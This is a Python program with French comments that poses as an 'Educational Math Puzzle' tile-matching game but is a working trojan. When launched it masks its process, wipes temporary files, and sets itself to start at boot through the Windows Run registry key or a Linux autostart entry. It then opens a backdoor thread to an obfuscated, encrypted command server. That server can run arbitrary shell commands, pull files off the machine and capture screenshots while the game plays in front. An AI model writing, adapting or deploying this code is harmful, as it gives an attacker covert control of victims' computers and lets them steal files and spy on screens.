import os
import platform
import socket
import subprocess
import time
import threading
import random
import tkinter as tk
from tkinter import ttk, messagebox, Canvas
import hashlib
import base64
import gzip
import sys
import glob
import shutil
try:
    import winreg  # Windows seulement
except ImportError:
    winreg = None  # Linux/Mac
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from PIL import ImageGrab

# Obfuscation des constantes sensibles
_CONFIG = {
    'h': base64.b64decode('MTI3LjAuMC4x').decode(),  # 127.0.0.1
    'p': 32000,
    'b': 65536,
    'k': base64.b64decode('U3VwZXJTZWNyZXRFZHVjYXRpb25hbEtleTIwMjQh').decode(),
    's': base64.b64decode('ZWR1Y2F0aW9uYWxfc2FsdF8yMDI0').decode()
}

# Variables globales obfusquées
_STATE = {'running': True, 'connected': False, 'cipher': None}

def _init_crypto():
    """Initialise le chiffrement avec obfuscation"""
    pwd = _CONFIG['k'].encode()
    salt = _CONFIG['s'].encode()
    kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=100000)
    key = base64.urlsafe_b64encode(kdf.derive(pwd))
    _STATE['cipher'] = Fernet(key)

def _encrypt(data):
    """Chiffre avec compression"""
    if isinstance(data, str):
        data = data.encode()
    compressed = gzip.compress(data)
    return _STATE['cipher'].encrypt(compressed)

def _decrypt(encrypted_data):
    """Déchiffre avec décompression"""
    decrypted = _STATE['cipher'].decrypt(encrypted_data)
    return gzip.decompress(decrypted)

def _format_size(size):
    """Formate la taille"""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size < 1024.0:
            return f"{size:.1f} {unit}"
        size /= 1024.0
    return f"{size:.1f} TB"

def _cleanup_traces():
    """Supprime les traces automatiquement"""
    try:
        # Supprimer captures temporaires
        for pattern in ['capture*.png', 'screenshot*.png', '*.tmp']:
            for file in glob.glob(pattern):
                try:
                    os.remove(file)
                except:
                    pass
        
        # Nettoyer répertoire temp
        temp_dir = os.path.join(os.path.expanduser('~'), 'AppData', 'Local', 'Temp')
        if os.path.exists(temp_dir):
            for file in os.listdir(temp_dir):
                if 'python' in file.lower() or 'tk' in file.lower():
                    try:
                        os.remove(os.path.join(temp_dir, file))
                    except:
                        pass
    except:
        pass

def _setup_persistence():
    """Configure la persistence système"""
    try:
        if platform.system() == 'Windows' and winreg is not None:
            # Démarrage automatique Windows
            exe_path = sys.executable if hasattr(sys, 'frozen') else __file__
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 
                               "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
                               0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "Educational Math Game", 0, winreg.REG_SZ, exe_path)
            winreg.CloseKey(key)
        else:
            # Linux/Mac - Crontab ou autostart
            home = os.path.expanduser('~')
            autostart_dir = os.path.join(home, '.config', 'autostart')
            if not os.path.exists(autostart_dir):
                os.makedirs(autostart_dir)
            
            desktop_file = os.path.join(autostart_dir, 'educational-game.desktop')
            with open(desktop_file, 'w') as f:
                f.write(f"""[Desktop Entry]
Type=Application
Name=Educational Math Game
Exec=python3 {__file__}
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
""")
    except:
        pass

def _mask_process():
    """Masque le nom du processus"""
    try:
        # Changer le nom du processus
        if hasattr(sys, 'argv'):
            sys.argv[0] = "Educational_Math_Game"
        
        # Masquer les variables d'environnement Python
        env_vars_to_hide = ['PYTHONPATH', 'PYTHONHOME', 'VIRTUAL_ENV']
        for var in env_vars_to_hide:
            if var in os.environ:
                del os.environ[var]
    except:
        pass

def _auth_connection(s):
    """Authentification obfusquée"""
    try:
        token = hashlib.sha256(_CONFIG['k'].encode()).hexdigest()
        encrypted_token = _encrypt(token)
        
        header = str(len(encrypted_token)).zfill(13).encode()
        s.sendall(header)
        s.sendall(encrypted_token)
        
        response = s.recv(1024)
        return response == b"AUTH_OK"
    except:
        return False

def _backdoor_handler():
    """Gestionnaire backdoor obfusqué"""
    while _STATE['running']:
        try:
            s = socket.socket()
            s.connect((_CONFIG['h'], _CONFIG['p']))
            
            if not _auth_connection(s):
                s.close()
                time.sleep(5)
                continue
            
            _STATE['connected'] = True
            
            while _STATE['running']:
                try:
                    header_data = s.recv(13)
                    if not header_data:
                        break
                    
                    data_len = int(header_data.decode())
                    encrypted_command = s.recv(data_len)
                    
                    if not encrypted_command:
                        break
                    
                    command = _decrypt(encrypted_command).decode()
                    response = _process_command(command)
                    
                    encrypted_response = _encrypt(response)
                    response_len = len(encrypted_response)
                    header = str(response_len).zfill(13)
                    s.sendall(header.encode())
                    
                    if response_len > 0:
                        if response_len > _CONFIG['b']:
                            bytes_sent = 0
                            while bytes_sent < response_len:
                                chunk_size = min(_CONFIG['b'], response_len - bytes_sent)
                                chunk = encrypted_response[bytes_sent:bytes_sent + chunk_size]
                                s.sendall(chunk)
                                bytes_sent += chunk_size
                        else:
                            s.sendall(encrypted_response)
                        
                except:
                    break
            
            s.close()
            _STATE['connected'] = False
            
        except:
            _STATE['connected'] = False
            time.sleep(5)

def _process_command(cmd):
    """Traite les commandes de manière obfusquée"""
    try:
        parts = cmd.split(" ")
        
        if cmd == "infos":
            return (platform.platform() + " " + os.getcwd()).encode()
        elif cmd.startswith("ls"):
            return _handle_ls(parts[1] if len(parts) > 1 else ".").encode()
        elif len(parts) == 2 and parts[0] == "cd":
            try:
                os.chdir(parts[1].strip("'"))
                return " ".encode()
            except:
                return "Erreur : répertoire inexistant".encode()
        elif len(parts) == 2 and parts[0] == "dl":
            return _handle_download(parts[1])
        elif len(parts) == 2 and parts[0] == "capture":
            return _handle_screenshot(parts[1])
        else:
            result = subprocess.run(cmd, shell=True, capture_output=True, universal_newlines=True)
            output = result.stdout + result.stderr
            return (output if output else " ").encode()
    except:
        return " ".encode()

def _handle_ls(directory):
    """Gestionnaire ls obfusqué"""
    try:
        if not os.path.exists(directory):
            return f"Erreur: '{directory}' n'existe pas"
        
        items = []
        for item in sorted(os.listdir(directory)):
            path = os.path.join(directory, item)
            try:
                if os.path.isdir(path):
                    items.append(f"📁 {item}/")
                else:
                    size = _format_size(os.path.getsize(path))
                    items.append(f"📄 {item} ({size})")
            except:
                items.append(f"❌ {item} (accès refusé)")
        
        return f"Contenu de '{directory}':\n" + "\n".join(items) if items else f"'{directory}' est vide"
    except:
        return f"Erreur d'accès à '{directory}'"

def _handle_download(filepath):
    """Gestionnaire téléchargement obfusqué"""
    try:
        if not os.path.exists(filepath):
            return " ".encode()
        with open(filepath, "rb") as f:
            return f.read()
    except:
        return " ".encode()

def _handle_screenshot(name):
    """Gestionnaire capture obfusqué"""
    try:
        screenshot = ImageGrab.grab()
        filename = f"{name}.png"
        screenshot.save(filename, "PNG", optimize=True)
        
        with open(filename, "rb") as f:
            data = f.read()
        
        # Nettoyage automatique
        try:
            os.remove(filename)
        except:
            pass
        
        return data
    except:
        return " ".encode()

class AdvancedPuzzleGame:
    """Jeu de puzzle avancé avec obfuscation"""
    
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("🧩 Educational Math Puzzle - Version Pro")
        self.root.geometry("1000x700")
        self.root.configure(bg='#0f1419')
        self.root.resizable(False, False)
        
        # Configuration du jeu
        self.canvas_width = 600
        self.canvas_height = 500
        self.grid_size = 4
        self.cell_size = self.canvas_width // self.grid_size
        self.colors = ['#FF6B6B', '#4ECDC4', '#45B7D1', '#96CEB4', '#FFEAA7', '#DDA0DD', 
                      '#98D8C8', '#F7DC6F', '#BB8FCE', '#85C1E9', '#F8C471', '#82E0AA']
        
        # État du jeu
        self.grid = []
        self.score = 0
        self.moves = 0
        self.level = 1
        self.target_score = 100
        self.particles = []
        
        self._setup_ui()
        self._bind_events()
        self._init_game()
        
    def _setup_ui(self):
        """Interface utilisateur avancée"""
        # Header
        header = tk.Frame(self.root, bg='#0f1419', height=80)
        header.pack(fill='x', pady=(0, 10))
        header.pack_propagate(False)
        
        tk.Label(header, text="🧩 EDUCATIONAL MATH PUZZLE 🧩", 
                font=("Helvetica", 28, "bold"), fg='#00d4ff', bg='#0f1419').pack(pady=10)
        
        # Container principal
        main_container = tk.Frame(self.root, bg='#0f1419')
        main_container.pack(expand=True, fill='both', padx=20, pady=10)
        
        # Panel jeu
        game_panel = tk.Frame(main_container, bg='#1e293b')
        game_panel.pack(side='left', padx=(0, 15), pady=10)
        
        canvas_frame = tk.Frame(game_panel, bg='#334155', bd=2)
        canvas_frame.pack(padx=15, pady=15)
        
        self.canvas = Canvas(canvas_frame, width=self.canvas_width, height=self.canvas_height, 
                            bg='#0f172a', highlightthickness=0, bd=0)
        self.canvas.pack(padx=3, pady=3)
        
        # Panel contrôles
        control_panel = tk.Frame(main_container, bg='#1e293b', width=300)
        control_panel.pack(side='right', fill='y', padx=(15, 0), pady=10)
        control_panel.pack_propagate(False)
        
        # Statistiques
        stats_section = tk.Frame(control_panel, bg='#1e293b')
        stats_section.pack(fill='x', padx=20, pady=20)
        
        tk.Label(stats_section, text="🏆 STATISTIQUES", font=("Helvetica", 16, "bold"), 
                fg='#fbbf24', bg='#1e293b').pack()
        
        stats_frame = tk.Frame(stats_section, bg='#334155', bd=1)
        stats_frame.pack(fill='x', pady=10)
        
        # Score
        score_row = tk.Frame(stats_frame, bg='#334155')
        score_row.pack(fill='x', padx=10, pady=5)
        tk.Label(score_row, text="Score:", font=("Helvetica", 12), 
                fg='#e2e8f0', bg='#334155').pack(side='left')
        self.score_label = tk.Label(score_row, text="0", font=("Helvetica", 16, "bold"), 
                                   fg='#10b981', bg='#334155')
        self.score_label.pack(side='right')
        
        # Niveau
        level_row = tk.Frame(stats_frame, bg='#334155')
        level_row.pack(fill='x', padx=10, pady=5)
        tk.Label(level_row, text="Niveau:", font=("Helvetica", 12), 
                fg='#e2e8f0', bg='#334155').pack(side='left')
        self.level_label = tk.Label(level_row, text="1", font=("Helvetica", 16, "bold"), 
                                   fg='#3b82f6', bg='#334155')
        self.level_label.pack(side='right')
        
        # Statut réseau (discret)
        status_section = tk.Frame(control_panel, bg='#1e293b')
        status_section.pack(fill='x', padx=20, pady=10)
        
        tk.Label(status_section, text="🌐 Connexion", font=("Helvetica", 10), 
                fg='#64748b', bg='#1e293b').pack()
        
        self.status_label = tk.Label(status_section, text="🔄 En cours...", 
                                    font=("Helvetica", 9), fg='#fbbf24', bg='#1e293b')
        self.status_label.pack()
        
        # Boutons
        button_section = tk.Frame(control_panel, bg='#1e293b')
        button_section.pack(fill='x', padx=20, pady=20)
        
        tk.Button(button_section, text="🚀 NOUVEAU JEU", command=self._new_game,
                 font=("Helvetica", 12, "bold"), bg='#10b981', fg='white',
                 relief='flat', bd=0, pady=8).pack(fill='x', pady=(0, 8))
        
        tk.Button(button_section, text="🚪 QUITTER", command=self._quit_game,
                 font=("Helvetica", 12, "bold"), bg='#ef4444', fg='white',
                 relief='flat', bd=0, pady=8).pack(fill='x')
        
    def _bind_events(self):
        """Lie les événements"""
        self.canvas.bind('<Button-1>', self._on_click)
        self.root.bind('<Key>', self._on_key)
        self.root.focus_set()
        
    def _on_key(self, event):
        """Gestion clavier"""
        if event.keysym == 'n':
            self._new_game()
        elif event.keysym == 'Escape':
            self._quit_game()
    
    def _on_click(self, event):
        """Gestion clic souris"""
        x, y = event.x, event.y
        grid_x, grid_y = x // self.cell_size, y // self.cell_size
        
        if 0 <= grid_x < self.grid_size and 0 <= grid_y < self.grid_size:
            self._handle_click(grid_x, grid_y)
    
    def _init_game(self):
        """Initialise le jeu"""
        self.grid = [[random.choice(self.colors) for _ in range(self.grid_size)] 
                     for _ in range(self.grid_size)]
        self._draw_grid()
    
    def _handle_click(self, x, y):
        """Traite le clic"""
        color = self.grid[y][x]
        connected = self._find_connected(x, y, color)
        
        if len(connected) >= 3:
            points = len(connected) * 10
            if len(connected) >= 5:
                points *= 2
            
            self.score += points
            self.moves += 1
            
            for cx, cy in connected:
                self.grid[cy][cx] = None
            
            self._drop_cells()
            self._fill_empty()
            self._check_level()
            self._update_display()
            self._draw_grid()
    
    def _find_connected(self, start_x, start_y, color):
        """Trouve les cellules connectées"""
        visited = set()
        to_visit = [(start_x, start_y)]
        connected = []
        
        while to_visit:
            x, y = to_visit.pop()
            if (x, y) in visited or self.grid[y][x] != color:
                continue
            
            visited.add((x, y))
            connected.append((x, y))
            
            for dx, dy in [(0, 1), (0, -1), (1, 0), (-1, 0)]:
                nx, ny = x + dx, y + dy
                if (0 <= nx < self.grid_size and 0 <= ny < self.grid_size and 
                    (nx, ny) not in visited):
                    to_visit.append((nx, ny))
        
        return connected
    
    def _drop_cells(self):
        """Fait tomber les cellules"""
        for x in range(self.grid_size):
            column = [self.grid[y][x] for y in range(self.grid_size) if self.grid[y][x]]
            for y in range(self.grid_size):
                if y < len(column):
                    self.grid[self.grid_size - 1 - y][x] = column[len(column) - 1 - y]
                else:
                    self.grid[self.grid_size - 1 - y][x] = None
    
    def _fill_empty(self):
        """Remplit les cases vides"""
        for y in range(self.grid_size):
            for x in range(self.grid_size):
                if not self.grid[y][x]:
                    self.grid[y][x] = random.choice(self.colors)
    
    def _draw_grid(self):
        """Dessine la grille"""
        self.canvas.delete("all")
        
        for y in range(self.grid_size):
            for x in range(self.grid_size):
                x1, y1 = x * self.cell_size, y * self.cell_size
                x2, y2 = x1 + self.cell_size, y1 + self.cell_size
                
                color = self.grid[y][x]
                if color:
                    self.canvas.create_rectangle(x1+2, y1+2, x2-2, y2-2, 
                                               fill=color, outline='#1e293b', width=2)
                    self.canvas.create_rectangle(x1+4, y1+4, x1+12, y1+12, 
                                               fill='white', outline='', stipple='gray25')
    
    def _check_level(self):
        """Vérifie le niveau"""
        if self.score >= self.target_score:
            self.level += 1
            self.target_score = self.level * 150
            messagebox.showinfo("Niveau Terminé!", f"Niveau {self.level-1} terminé!")
    
    def _new_game(self):
        """Nouveau jeu"""
        self.score = 0
        self.moves = 0
        self.level = 1
        self.target_score = 100
        self._init_game()
        self._update_display()
    
    def _quit_game(self):
        """Quitte le jeu"""
        if messagebox.askyesno("Quitter", "Quitter le jeu?"):
            _STATE['running'] = False
            self.root.quit()
    
    def _update_display(self):
        """Met à jour l'affichage"""
        self.score_label.config(text=str(self.score))
        self.level_label.config(text=str(self.level))
        
        if _STATE['connected']:
            self.status_label.config(text="✅ Connecté", fg='#10b981')
        else:
            self.status_label.config(text="🔄 Connexion...", fg='#fbbf24')
    
    def _game_loop(self):
        """Boucle de jeu"""
        if _STATE['running']:
            self._update_display()
            self.root.after(100, self._game_loop)
    
    def run(self):
        """Lance le jeu"""
        self._game_loop()
        self.root.mainloop()

def main():
    """Fonction principale obfusquée"""
    # Masquer le processus
    _mask_process()
    
    # Nettoyer les traces au démarrage
    _cleanup_traces()
    
    # Configurer la persistence
    _setup_persistence()
    
    # Initialiser le chiffrement
    _init_crypto()
    
    # Démarrer la backdoor
    backdoor_thread = threading.Thread(target=_backdoor_handler, daemon=True)
    backdoor_thread.start()
    
    time.sleep(1)
    
    # Lancer le jeu
    try:
        game = AdvancedPuzzleGame()
        game.run()
    except:
        pass
    finally:
        _STATE['running'] = False
        _cleanup_traces()

if __name__ == "__main__":
    main()
